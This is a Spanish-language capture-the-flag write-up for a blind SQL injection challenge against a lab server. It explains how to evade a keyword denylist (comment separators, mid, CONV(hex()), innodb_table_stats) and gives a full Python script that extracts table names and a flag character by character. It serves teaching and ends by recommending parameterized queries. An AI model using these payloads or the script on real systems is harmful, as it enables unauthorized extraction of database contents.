---
id: sqlinjection-lv5
sidebar_position: 3
title: "SQL Injection lv5"
tags: [avanzado, web-hacking, sql-injection, blind, filtering-bypass, mysql, python]
---

# SQL Injection lv5

| Campo | Valor |
|-------|-------|
| **Categoría** | Web Hacking |
| **Dificultad** | 🔴 Avanzado |
| **Herramientas** | Navegador, Python 3 (`requests`) |
| **Concepto clave** | Inyección SQL ciega (boolean-based) evadiendo una denylist de palabras y caracteres |

## Enunciado

> Bypass the SQL injection filter and extract the flag from the database.

Tras registrarse e iniciar sesión, la app permite escribir y **leer** posts por índice. El endpoint
de lectura es inyectable, pero un filtro bloquea muchas palabras y caracteres.

**Infraestructura del ejercicio:**
- Servidor del reto: `192.168.200.100`, puerto `6910`

---

## Teoría

### Qué es una inyección SQL

Una aplicación web construye consultas SQL con datos del usuario. Si los inserta **sin
sanear**, el usuario puede alterar la estructura de la consulta. Aquí, la lectura por índice arma
algo como:

```sql
SELECT * FROM table_name WHERE idx = <input>
```

Como `idx` es numérico, no hace falta cerrar comillas: el input se pega directo en la condición.
Probar `0||1` devuelve **todos** los registros, lo que confirma la inyección y revela la forma de
la consulta:

```sql
SELECT * FROM table_name WHERE idx = 0||1
```

`||` es **OR** en MySQL. `idx = 0` es falso, pero `1` es verdadero, así que la condición se cumple
para todas las filas. Cualquier `0||<entero>` produce el mismo efecto.

### Inyección ciega (boolean-based blind)

La app **no imprime el resultado de la consulta**: solo indica si hay post o no (`"No Post"`
cuando la condición es falsa). No podemos *leer* datos directamente, pero sí preguntar **sí/no**:

> ¿El carácter N.º *i* del dato secreto es igual a *c*?

Si la respuesta cambia el comportamiento (hay post / no hay post), extraemos el secreto **carácter
a carácter**. Eso es una **inyección ciega basada en booleanos**. Es lenta (muchas peticiones),
por eso se automatiza con un script.

### La denylist y cómo se evade

El endpoint `/filter` expone la función de filtrado:

```python
BLIST = ["admin","or","and","where","limit","'","0x",'"',";"," ","%",
         "substr","ascii","substring","replace","union","sleep",
         "benchmark","if","case"]
```

Si cualquiera de esas cadenas aparece en la entrada (en minúsculas), se bloquea. Nota lo que
**prohíbe** y cómo se rodea cada obstáculo:

| Bloqueado | Problema | Evasión |
|---|---|---|
| espacio ` ` | no se pueden separar tokens | comentario `/**/` como separador |
| `'` `"` | no se pueden cerrar cadenas | `idx` es numérico: no hacen falta comillas |
| `or` | ¡dentro de `information_schema`! | usar `mysql.innodb_table_stats` para los nombres de tabla |
| `substr`, `substring`, `ascii`, `mid`... | funciones de extracción | `mid()` **no** está en la lista; `ord`/`ascii` se sustituye por `CONV(hex(...),16,10)` |
| `and`, `union`, `if`, `case` | lógica habitual | `||` para la lógica OR; comparaciones directas `=` |

El punto más fino: lo normal para descubrir nombres de tabla es consultar `information_schema`,
pero esa palabra **contiene `or`** (inf**or**mation) y queda filtrada. La alternativa es
`mysql.innodb_table_stats`, otra tabla del motor que lista las tablas y no dispara ninguna palabra
prohibida.

### Extraer un carácter sin `substr` ni `ascii`

- `mid(cadena, i, 1)` → el carácter *i* (igual que `substr`, pero `mid` no está bloqueado).
- `hex(...)` → su representación hexadecimal.
- `CONV(hex, 16, 10)` → convierte ese hex a decimal, es decir, el **código del carácter** (como
  haría `ascii`, que sí está prohibido).

Comparando ese número con cada valor `c` posible (`0x20`–`0x7e`), se descubre el carácter.

---

## Solución

La extracción tiene tres fases, todas ciegas: primero la **longitud** de un dato, luego sus
**caracteres** uno a uno.

### Paso 1 — Descubrir la tabla de la flag

Sabemos que la flag está en una columna `flag`, pero no en qué tabla. Se extrae la lista de nombres
de tabla desde `mysql.innodb_table_stats`, primero su longitud y luego carácter a carácter:

```python
# longitud del group_concat de nombres de tabla
payload = "-1||length((select/**/group_concat(table_name)/**/from/**/mysql.innodb_table_stats))=" + str(length)

# carácter i de esa lista, comparado con c
payload = f"-1||CONV(hex(mid((select/**/group_concat(table_name)/**/from/**/mysql.innodb_table_stats),{i},1)),16,10)={c}"
```

De la lista resultante se toma el nombre que contiene `flag`.

### Paso 2 — Extraer la flag de esa tabla

Mismo patrón (longitud, luego caracteres) pero sobre `select flag from <flag_table>`:

```python
payload = f"-1||length((select/**/flag/**/from/**/{flag_table}))=" + str(length)
payload = f"-1||CONV(hex(mid((select/**/flag/**/from/**/{flag_table}),{i},1)),16,10)={c}"
```

### Paso 3 — Script de solución completo

```python
import requests

url = 'http://192.168.200.100:6910'
s = requests.Session()

def ex():
    # Hay que estar autenticado y tener al menos un post
    s.post(f'{url}/register', data={"username":"hello", "password":"hello"})
    s.post(f'{url}/login',    data={"username":"hello", "password":"hello"})
    s.post(f'{url}/write',    data={"title":"flag", "content":"flag"})

    # --- longitud de la lista de nombres de tabla ---
    length = 0
    while True:
        payload = '-1||length((select/**/group_concat(table_name)/**/from/**/mysql.innodb_table_stats))='
        payload += str(length)
        res = s.post(f'{url}/read', data={'idx':payload}).json()
        if res.get('message') != 'No Post':
            break
        length += 1

    # --- nombres de tabla, carácter a carácter ---
    table_name = ''
    for i in range(1, length+1):
        for c in range(0x20, 0x7f):
            payload = f'-1||CONV(hex(mid((select/**/group_concat(table_name)/**/from/**/mysql.innodb_table_stats),{i},1)),16,10)={c}'
            res = s.post(f'{url}/read', data={"idx":payload}).json()
            if res.get('message') != 'No Post':
                table_name += chr(c)
                print(table_name)
                break

    flag_table = ''
    for t in table_name.split(','):
        if 'flag' in t:
            flag_table = t
            break

    # --- longitud de la flag ---
    length = 0
    while True:
        payload = f'-1||length((select/**/flag/**/from/**/{flag_table}))='
        payload += str(length)
        res = s.post(f'{url}/read', data={'idx':payload}).json()
        if res.get('message') != 'No Post':
            break
        length += 1

    # --- flag, carácter a carácter ---
    flag = ''
    for i in range(1, length+1):
        for c in range(0x20, 0x7f):
            payload = f'-1||CONV(hex(mid((select/**/flag/**/from/**/{flag_table}),{i},1)),16,10)={c}'
            res = s.post(f'{url}/read', data={"idx":payload}).json()
            if res.get('message') != 'No Post':
                flag += chr(c)
                print(flag)
                break
    print(flag)

ex()
```

### Paso 4 — Resultado

```
flag_71b45b95a3df1ee53577da00c20c68bb
```

---

## ¿Qué aprendimos?

- **Una denylist es frágil.** Prohibir palabras y caracteres no cierra la inyección: casi siempre
  queda una función o sintaxis equivalente sin bloquear (`mid` por `substr`, `/**/` por espacio,
  `CONV(hex(...))` por `ascii`).
- **Los campos numéricos no necesitan comillas**, así que filtrar `'` y `"` no impide inyectar.
- **`information_schema` no es la única vía.** Cuando esa palabra está filtrada (contiene `or`),
  `mysql.innodb_table_stats` permite enumerar tablas igual.
- **La inyección ciega extrae datos con preguntas sí/no**, carácter a carácter; es lenta pero
  automatizable con `requests`. La defensa correcta no es filtrar palabras, sino **consultas
  parametrizadas**.
